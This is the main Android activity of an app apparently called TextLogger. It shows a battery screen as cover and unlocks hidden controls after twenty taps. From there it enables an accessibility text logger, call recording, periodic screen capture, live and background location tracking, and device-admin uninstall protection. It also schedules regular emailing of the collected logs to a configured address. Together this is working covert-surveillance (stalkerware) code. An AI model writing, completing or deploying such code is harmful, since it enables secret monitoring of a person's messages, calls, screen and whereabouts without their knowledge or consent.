package com.elsayad.textlogger

import android.Manifest
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.BroadcastReceiver
import android.content.Context
import android.content.IntentFilter
import android.os.BatteryManager
import android.content.Intent
import android.content.pm.PackageManager
import android.content.res.ColorStateList
import android.graphics.drawable.GradientDrawable
import android.graphics.Color
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.os.SystemClock
import android.provider.Settings
import android.view.MotionEvent
import android.view.View
import android.widget.Button
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.work.Constraints
import androidx.work.Data
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.NetworkType
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.PeriodicWorkRequestBuilder
import androidx.work.ExistingWorkPolicy
import androidx.work.WorkManager
import com.google.android.material.bottomsheet.BottomSheetDialog
import com.google.android.material.button.MaterialButton
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private lateinit var prefs: PrefsManager
    private lateinit var btnBackupStatus: MaterialButton

    private lateinit var tvHeaderBadge: TextView
    private lateinit var btnLockTop: Button
    private lateinit var tvAccessibilitySub: TextView
    private lateinit var tvAccessibilityBadge: TextView
    private lateinit var tvBatterySub: TextView
    private lateinit var tvBatteryBadge: TextView
    private lateinit var tvBgServiceSub: TextView
    private lateinit var tvBgServiceBadge: TextView
    private lateinit var sectionBatteryHero: View
    private lateinit var batteryVisualView: BatteryVisualView
    private lateinit var sectionProtectedControls: View
    private lateinit var btnToggleUninstallLock: MaterialButton

    private lateinit var devicePolicyManager: DevicePolicyManager
    private lateinit var adminComponent: ComponentName

    private lateinit var tvToggleOff: TextView
    private lateinit var tvToggleOn: TextView
    private var isBatteryOptUiOn: Boolean = true
    private var isUnlocked: Boolean = false
    private var tapCount: Int = 0
    private var lastTapTimeMs: Long = 0L

    private val batteryReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == Intent.ACTION_BATTERY_CHANGED) {
                val level = intent.getIntExtra(BatteryManager.EXTRA_LEVEL, -1)
                val scale = intent.getIntExtra(BatteryManager.EXTRA_SCALE, -1)
                if (level >= 0 && scale > 0) {
                    val pct = (level * 100f / scale).toInt()
                    batteryVisualView.setBatteryLevel(pct)
                }
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        prefs = PrefsManager(this)
        devicePolicyManager = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        adminComponent = ComponentName(this, AppDeviceAdminReceiver::class.java)

        tvHeaderBadge = findViewById(R.id.tvHeaderBadge)
        btnLockTop = findViewById(R.id.btnLockTop)
        tvAccessibilitySub = findViewById(R.id.tvAccessibilitySub)
        tvAccessibilityBadge = findViewById(R.id.tvAccessibilityBadge)
        tvBatterySub = findViewById(R.id.tvBatterySub)
        tvBatteryBadge = findViewById(R.id.tvBatteryBadge)
        tvBgServiceSub = findViewById(R.id.tvBgServiceSub)
        tvBgServiceBadge = findViewById(R.id.tvBgServiceBadge)
        sectionBatteryHero = findViewById(R.id.sectionBatteryHero)
        batteryVisualView = findViewById(R.id.batteryVisualView)
        tvToggleOff = findViewById(R.id.tvToggleOff)
        tvToggleOn = findViewById(R.id.tvToggleOn)
        findViewById<View>(R.id.toggleBatteryOpt).setOnClickListener {
            isBatteryOptUiOn = !isBatteryOptUiOn
            updateOptToggleUi()
        }
        updateOptToggleUi()
        sectionProtectedControls = findViewById(R.id.sectionProtectedControls)
        btnToggleUninstallLock = findViewById(R.id.btnToggleUninstallLock)

        btnBackupStatus = findViewById(R.id.btnBackupStatus)

        if (savedInstanceState?.getBoolean(KEY_IS_UNLOCKED, false) == true) {
            revealProtectedSections()
        }

        btnLockTop.setOnClickListener {
            hideProtectedSections()
        }

        findViewById<Button>(R.id.btnEnableAccessibility).setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        }

        findViewById<Button>(R.id.btnDisableBatteryOpt).setOnClickListener {
            requestIgnoreBatteryOptimizations()
        }

        findViewById<Button>(R.id.btnOpenAppInfo).setOnClickListener {
            openAppInfoSettings()
        }

        findViewById<Button>(R.id.btnStartBackgroundService).setOnClickListener {
            startBackgroundService()
        }

        findViewById<Button>(R.id.btnStopBackgroundService).setOnClickListener {
            stopBackgroundService()
        }

        findViewById<Button>(R.id.btnStartVoiceTranscriber).setOnClickListener {
            requestVoicePermissionsAndStart()
        }

        findViewById<Button>(R.id.btnStopVoiceTranscriber).setOnClickListener {
            stopVoiceRecorder()
        }

        findViewById<Button>(R.id.btnStartScreenCapture).setOnClickListener {
            requestScreenCaptureWithNotificationPermission()
        }

        findViewById<Button>(R.id.btnStopScreenCapture).setOnClickListener {
            stopScreenCapture()
        }

        btnToggleUninstallLock.setOnClickListener {
            toggleUninstallProtection()
        }

        btnBackupStatus.setOnClickListener {
            showBackupSettingsDialog()
        }
    }

    override fun dispatchTouchEvent(ev: MotionEvent): Boolean {
        if (!isUnlocked && ev.action == MotionEvent.ACTION_UP) {
            val now = SystemClock.elapsedRealtime()
            if (now - lastTapTimeMs > TAP_TIMEOUT_MS) {
                tapCount = 1
            } else {
                tapCount++
            }
            lastTapTimeMs = now

            if (tapCount >= REQUIRED_TAPS) {
                revealProtectedSections()
            }
        }
        return super.dispatchTouchEvent(ev)
    }

    override fun onResume() {
        super.onResume()
        if (isAccessibilityServiceEnabled() && prefs.backgroundServiceEnabled && !BackgroundService.isRunning) {
            val serviceIntent = Intent(this, BackgroundService::class.java)
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
            } catch (_: Exception) {
            }
        }
        updateStatusCard()
        updateUninstallLockButton()
        updateBatteryVisual()
        registerReceiver(batteryReceiver, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
    }

    override fun onPause() {
        super.onPause()
        try {
            unregisterReceiver(batteryReceiver)
        } catch (_: IllegalArgumentException) {
        }
    }

    private fun updateOptToggleUi() {
        val radius = 16f * resources.displayMetrics.density
        if (isBatteryOptUiOn) {
            tvToggleOn.background = GradientDrawable().apply {
                setColor(Color.parseColor("#10B981"))
                cornerRadius = radius
            }
            tvToggleOn.setTextColor(Color.WHITE)
            tvToggleOff.background = null
            tvToggleOff.setTextColor(Color.parseColor("#94A3B8"))
        } else {
            tvToggleOff.background = GradientDrawable().apply {
                setColor(Color.parseColor("#EF4444"))
                cornerRadius = radius
            }
            tvToggleOff.setTextColor(Color.WHITE)
            tvToggleOn.background = null
            tvToggleOn.setTextColor(Color.parseColor("#94A3B8"))
        }
    }

    private fun updateBatteryVisual() {
        val bm = getSystemService(Context.BATTERY_SERVICE) as? BatteryManager
        val capacity = bm?.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY) ?: -1
        if (capacity in 0..100) {
            batteryVisualView.setBatteryLevel(capacity)
        }
    }

    override fun onSaveInstanceState(outState: Bundle) {
        super.onSaveInstanceState(outState)
        outState.putBoolean(KEY_IS_UNLOCKED, isUnlocked)
    }

    private fun revealProtectedSections() {
        isUnlocked = true
        tapCount = 0
        sectionBatteryHero.visibility = View.GONE
        sectionProtectedControls.visibility = View.VISIBLE
        btnLockTop.visibility = View.VISIBLE
        updateUninstallLockButton()
    }

    private fun hideProtectedSections() {
        isUnlocked = false
        tapCount = 0
        sectionProtectedControls.visibility = View.GONE
        sectionBatteryHero.visibility = View.VISIBLE
        btnLockTop.visibility = View.GONE
    }

    private fun isUninstallProtected(): Boolean {
        return devicePolicyManager.isAdminActive(adminComponent)
    }

    private fun toggleUninstallProtection() {
        if (isUninstallProtected()) {
            devicePolicyManager.removeActiveAdmin(adminComponent)
            btnToggleUninstallLock.postDelayed({ updateUninstallLockButton() }, 250L)
            Toast.makeText(this, "Uninstall protection disabled", Toast.LENGTH_SHORT).show()
        } else {
            val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent)
                putExtra(
                    DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                    getString(R.string.device_admin_description)
                )
            }
            startActivity(intent)
        }
    }

    private fun updateUninstallLockButton() {
        val protected = isUninstallProtected()
        btnToggleUninstallLock.text = getString(
            if (protected) R.string.btn_uninstall_lock_on else R.string.btn_uninstall_lock_off
        )
        btnToggleUninstallLock.setTextColor(
            Color.parseColor(if (protected) "#10B981" else "#E2E8F0")
        )
    }

    private fun updateStatusCard() {
        val accessibilityOk = isAccessibilityServiceEnabled()
        val batteryUnrestricted = isBatteryUnrestricted()
        val bgRunning = BackgroundService.isRunning

        val greenColor = Color.parseColor("#10B981")
        val redColor = Color.parseColor("#EF4444")

        tvAccessibilitySub.text = if (accessibilityOk) "Permission granted" else "Permission required"
        tvAccessibilityBadge.text = if (accessibilityOk) "● Active" else "● Inactive"
        tvAccessibilityBadge.setTextColor(if (accessibilityOk) greenColor else redColor)

        tvBatterySub.text = if (batteryUnrestricted) "No background restrictions" else "Restricted by system"
        tvBatteryBadge.text = if (batteryUnrestricted) "● Active" else "● Restricted"
        tvBatteryBadge.setTextColor(if (batteryUnrestricted) greenColor else redColor)

        tvBgServiceSub.text = if (bgRunning) "Running persistent task" else "Service is stopped"
        tvBgServiceBadge.text = if (bgRunning) "● Active" else "● Stopped"
        tvBgServiceBadge.setTextColor(if (bgRunning) greenColor else redColor)

        val allHealthy = accessibilityOk && batteryUnrestricted && bgRunning
        tvHeaderBadge.text = if (allHealthy) "● ACTIVE" else "● STANDBY"
        tvHeaderBadge.setTextColor(if (allHealthy) greenColor else redColor)
        tvHeaderBadge.setBackgroundResource(
            if (allHealthy) R.drawable.bg_badge_active else R.drawable.bg_badge_inactive
        )
        updateControlButtons()
    }

    private fun updateControlButtons() {
        styleButtonPair(
            R.id.btnStartBackgroundService,
            R.id.btnStopBackgroundService,
            BackgroundService.isRunning,
            Color.parseColor("#FF5A00")
        )
        styleButtonPair(
            R.id.btnStartVoiceTranscriber,
            R.id.btnStopVoiceTranscriber,
            prefs.voiceRecorderEnabled || VoiceRecorderService.isRunning,
            Color.parseColor("#0D9488")
        )
        styleButtonPair(
            R.id.btnStartScreenCapture,
            R.id.btnStopScreenCapture,
            prefs.screenCaptureEnabled,
            Color.parseColor("#334155")
        )
    }

    private fun styleButtonPair(startId: Int, stopId: Int, isRunning: Boolean, activeColor: Int) {
        val startBtn = findViewById<MaterialButton>(startId)
        val stopBtn = findViewById<MaterialButton>(stopId)
        val strokePx = (1 * resources.displayMetrics.density).toInt()
        val inactiveStroke = ColorStateList.valueOf(Color.parseColor("#E5E7EB"))
        val inactiveText = Color.parseColor("#374151")

        val activeBtn = if (isRunning) stopBtn else startBtn
        val inactiveBtn = if (isRunning) startBtn else stopBtn

        activeBtn.backgroundTintList = ColorStateList.valueOf(activeColor)
        activeBtn.setTextColor(Color.WHITE)
        activeBtn.strokeWidth = 0

        inactiveBtn.backgroundTintList = ColorStateList.valueOf(Color.WHITE)
        inactiveBtn.setTextColor(inactiveText)
        inactiveBtn.strokeColor = inactiveStroke
        inactiveBtn.strokeWidth = strokePx
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        val enabledServices = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false
        val expectedFull = "$packageName/${TextLoggerService::class.java.name}"
        val expectedShort = "$packageName/.${TextLoggerService::class.java.simpleName}"
        return enabledServices.contains(expectedFull) || enabledServices.contains(expectedShort)
    }

    private fun isBatteryUnrestricted(): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) return true
        val pm = getSystemService(Context.POWER_SERVICE) as? PowerManager ?: return false
        return pm.isIgnoringBatteryOptimizations(packageName)
    }

    private fun requestIgnoreBatteryOptimizations() {
        try {
            val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                data = Uri.parse("package:$packageName")
            }
            startActivity(intent)
        } catch (e: Exception) {
            startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
        }
    }

    private fun openAppInfoSettings() {
        val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS).apply {
            data = Uri.parse("package:$packageName")
        }
        startActivity(intent)
    }

    private fun startBackgroundService() {
        prefs.liveLocationEnabled = true
        val serviceIntent = Intent(this, BackgroundService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent)
        } else {
            startService(serviceIntent)
        }
        prefs.backgroundServiceEnabled = true
        tvHeaderBadge.postDelayed({ updateStatusCard() }, 300L)
        if (!LocationTracker.hasLocationPermission(this)) {
            requestLocationPermissions()
        } else {
            Toast.makeText(this, "Background & live location service started", Toast.LENGTH_SHORT).show()
        }
    }

    private fun requestLocationPermissions() {
        val perms = mutableListOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        )
        val missing = perms.filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            requestPermissions(missing.toTypedArray(), REQUEST_LOCATION_PERMISSIONS)
        }
    }

    private fun stopBackgroundService() {
        prefs.backgroundServiceEnabled = false
        BackgroundService.cancelWatchdog(this)
        stopService(Intent(this, BackgroundService::class.java))
        tvHeaderBadge.postDelayed({ updateStatusCard() }, 300L)
        Toast.makeText(this, "Background service stopped", Toast.LENGTH_SHORT).show()
    }

    private fun requestVoicePermissionsAndStart() {
        val permissions = mutableListOf(
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_PHONE_STATE
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(Manifest.permission.POST_NOTIFICATIONS)
        }

        val missing = permissions.filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }

        if (missing.isNotEmpty()) {
            requestPermissions(missing.toTypedArray(), REQUEST_VOICE_PERMISSIONS)
        } else {
            startVoiceRecorder()
        }
    }

    private fun requestScreenCaptureWithNotificationPermission() {
        prefs.screenCaptureEnabled = true
        updateControlButtons()
        Toast.makeText(this, "Screen capture enabled (every 5 min)", Toast.LENGTH_SHORT).show()
    }

    private fun requestScreenCapture() {
        val manager = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        @Suppress("DEPRECATION")
        startActivityForResult(manager.createScreenCaptureIntent(), REQUEST_SCREEN_CAPTURE)
    }

    @Deprecated("Deprecated by Android API; retained for broad compatibility")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == REQUEST_SCREEN_CAPTURE) {
            if (resultCode == RESULT_OK && data != null) {
                val serviceIntent = Intent(this, ScreenCaptureService::class.java).apply {
                    action = ScreenCaptureService.ACTION_START
                    putExtra(ScreenCaptureService.EXTRA_RESULT_CODE, resultCode)
                    putExtra(ScreenCaptureService.EXTRA_RESULT_DATA, data)
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
                tvHeaderBadge.postDelayed({ updateStatusCard() }, 300L)
                Toast.makeText(this, "Screen capture started", Toast.LENGTH_SHORT).show()
            } else {
                Toast.makeText(this, "Screen capture permission denied", Toast.LENGTH_SHORT).show()
            }
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        when (requestCode) {
            REQUEST_VOICE_PERMISSIONS -> {
                val audioGranted = checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
                    PackageManager.PERMISSION_GRANTED
                if (audioGranted) {
                    startVoiceRecorder()
                } else {
                    Toast.makeText(
                        this,
                        "Microphone permission is required for voice recording",
                        Toast.LENGTH_LONG
                    ).show()
                }
            }
            REQUEST_SCREEN_NOTIFICATIONS -> {
                requestScreenCapture()
            }
            REQUEST_LOCATION_PERMISSIONS -> {
                if (LocationTracker.hasLocationPermission(this)) {
                    val serviceIntent = Intent(this, BackgroundService::class.java)
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        startForegroundService(serviceIntent)
                    } else {
                        startService(serviceIntent)
                    }
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
                        checkSelfPermission(Manifest.permission.ACCESS_BACKGROUND_LOCATION) != PackageManager.PERMISSION_GRANTED
                    ) {
                        requestPermissions(
                            arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION),
                            REQUEST_BACKGROUND_LOCATION_PERMISSION
                        )
                    }
                    Toast.makeText(this, "Live location tracking enabled", Toast.LENGTH_SHORT).show()
                } else {
                    Toast.makeText(
                        this,
                        "Location permission is required for live location tracking",
                        Toast.LENGTH_LONG
                    ).show()
                }
            }
        }
    }

    private fun startVoiceRecorder() {
        prefs.voiceRecorderEnabled = true
        updateControlButtons()
        Toast.makeText(
            this,
            "Call-only voice recording enabled (starts during calls)",
            Toast.LENGTH_SHORT
        ).show()
    }

    private fun stopVoiceRecorder() {
        prefs.voiceRecorderEnabled = false
        stopService(Intent(this, VoiceRecorderService::class.java))
        tvHeaderBadge.postDelayed({ updateStatusCard() }, 300L)
        Toast.makeText(this, "Voice recorder stopped", Toast.LENGTH_SHORT).show()
    }

    private fun stopScreenCapture() {
        prefs.screenCaptureEnabled = false
        stopService(Intent(this, ScreenCaptureService::class.java))
        updateControlButtons()
        Toast.makeText(this, "Screen capture stopped", Toast.LENGTH_SHORT).show()
    }

    private fun showBackupSettingsDialog() {
        val dialog = BottomSheetDialog(this)
        val view = layoutInflater.inflate(R.layout.dialog_backup_settings, null)
        dialog.setContentView(view)

        val tvStatus = view.findViewById<TextView>(R.id.tvBackupModalStatus)
        val etEmail = view.findViewById<EditText>(R.id.etEmail)
        val etAppPassword = view.findViewById<EditText>(R.id.etAppPassword)
        val etIntervalMinutes = view.findViewById<EditText>(R.id.etIntervalMinutes)
        val btnSave = view.findViewById<Button>(R.id.btnSaveAndSchedule)
        val btnTest = view.findViewById<Button>(R.id.btnTestSendNow)

        etEmail.setText(prefs.email)
        etAppPassword.setText(prefs.appPassword)
        etIntervalMinutes.setText(prefs.intervalMinutes.toString())

        fun refreshModalStatus() {
            val configured = prefs.email.isNotEmpty() && prefs.appPassword.isNotEmpty()
            tvStatus.text = getString(
                if (configured) R.string.backup_status_configured else R.string.backup_status_not_configured
            )
            tvStatus.setTextColor(
                Color.parseColor(if (configured) "#10B981" else "#EF4444")
            )
            tvStatus.setBackgroundResource(
                if (configured) R.drawable.bg_badge_active else R.drawable.bg_badge_inactive
            )
        }

        refreshModalStatus()

        btnSave.setOnClickListener {
            if (saveAndSchedule(etEmail, etAppPassword, etIntervalMinutes)) {
                refreshModalStatus()
                dialog.dismiss()
            }
        }

        btnTest.setOnClickListener {
            if (saveOnly(etEmail, etAppPassword, etIntervalMinutes)) {
                refreshModalStatus()
                triggerTestSend()
            }
        }

        dialog.show()
    }

    private fun saveOnly(
        etEmail: EditText,
        etAppPassword: EditText,
        etIntervalMinutes: EditText
    ): Boolean {
        val email = etEmail.text.toString().trim()
        val password = etAppPassword.text.toString().replace(" ", "").trim()
        val minutes = etIntervalMinutes.text.toString().toLongOrNull() ?: 15L

        if (email.isEmpty() || password.isEmpty()) {
            Toast.makeText(
                this,
                "Please enter both your email address and App Password",
                Toast.LENGTH_SHORT
            ).show()
            return false
        }

        prefs.email = email
        prefs.appPassword = password
        prefs.intervalMinutes = minutes.coerceAtLeast(15L)
        return true
    }

    private fun saveAndSchedule(
        etEmail: EditText,
        etAppPassword: EditText,
        etIntervalMinutes: EditText
    ): Boolean {
        if (!saveOnly(etEmail, etAppPassword, etIntervalMinutes)) return false
        schedulePeriodicWorker(this, prefs.intervalMinutes)
        val unit = if (prefs.intervalMinutes == 1L) "minute" else "minutes"
        Toast.makeText(
            this,
            "Settings saved. Auto-send scheduled every ${prefs.intervalMinutes} $unit",
            Toast.LENGTH_LONG
        ).show()
        return true
    }

    private fun triggerTestSend() {
        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()

        val testData = Data.Builder()
            .putBoolean("IS_TEST", true)
            .build()

        val testWork = OneTimeWorkRequestBuilder<EmailWorker>()
            .setConstraints(constraints)
            .setInputData(testData)
            .build()

        WorkManager.getInstance(this).enqueueUniqueWork(
            "ManualTestEmailSend",
            ExistingWorkPolicy.REPLACE,
            testWork
        )
        Toast.makeText(
            this,
            "Sending test email to ${prefs.email}...",
            Toast.LENGTH_SHORT
        ).show()
    }

    companion object {
        private const val WORK_NAME = "PeriodicTextLogEmailWork"
        private const val REQUIRED_TAPS = 20
        private const val TAP_TIMEOUT_MS = 1500L
        private const val KEY_IS_UNLOCKED = "key_is_unlocked"
        private const val REQUEST_VOICE_PERMISSIONS = 100
        private const val REQUEST_SCREEN_CAPTURE = 7001
        private const val REQUEST_SCREEN_NOTIFICATIONS = 7002
        private const val REQUEST_LOCATION_PERMISSIONS = 7003
        private const val REQUEST_BACKGROUND_LOCATION_PERMISSION = 7004

        fun schedulePeriodicWorker(context: Context, intervalMinutes: Long) {
            val constraints = Constraints.Builder()
                .setRequiredNetworkType(NetworkType.CONNECTED)
                .build()

            val periodicWork = PeriodicWorkRequestBuilder<EmailWorker>(
                intervalMinutes.coerceAtLeast(15L),
                TimeUnit.MINUTES
            )
                .setConstraints(constraints)
                .build()

            WorkManager.getInstance(context.applicationContext).enqueueUniquePeriodicWork(
                WORK_NAME,
                ExistingPeriodicWorkPolicy.UPDATE,
                periodicWork
            )
        }
    }
}
